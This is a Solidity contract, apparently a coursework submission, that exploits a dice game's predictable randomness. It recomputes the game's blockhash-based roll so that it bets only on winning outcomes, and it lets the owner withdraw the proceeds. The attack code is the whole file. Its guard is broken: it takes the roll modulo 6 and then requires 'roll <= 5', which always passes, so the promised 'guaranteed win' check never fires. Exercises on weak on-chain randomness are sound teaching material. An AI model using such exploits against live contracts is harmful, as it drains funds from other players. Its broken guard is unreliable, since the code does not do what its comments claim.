pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address payable _to, uint256 _amount) external onlyOwner {
        require(address(this).balance >= _amount, "Not enough balance");
        (bool success, ) = _to.call{value: _amount}("");
        require(success, "Withdraw failed");
    }
    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
         function riggedRoll() external {
        require(address(this).balance >= 0.002 ether, "Not enough ETH to roll");

        //Recreate the exact same randomness
        uint256 diceGameNonce = diceGame.nonce();

        uint256 roll = uint256(
            keccak256(
                abi.encodePacked(
                    blockhash(block.number - 1),
                    address(diceGame),
                    diceGameNonce
                )
            )
        ) % 6;

        //Only roll when it's a winning number
        require(roll <= 5, "Roll too high, abort");

        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    // 🧾 Allow contract to receive ETH
    receive() external payable {}

}
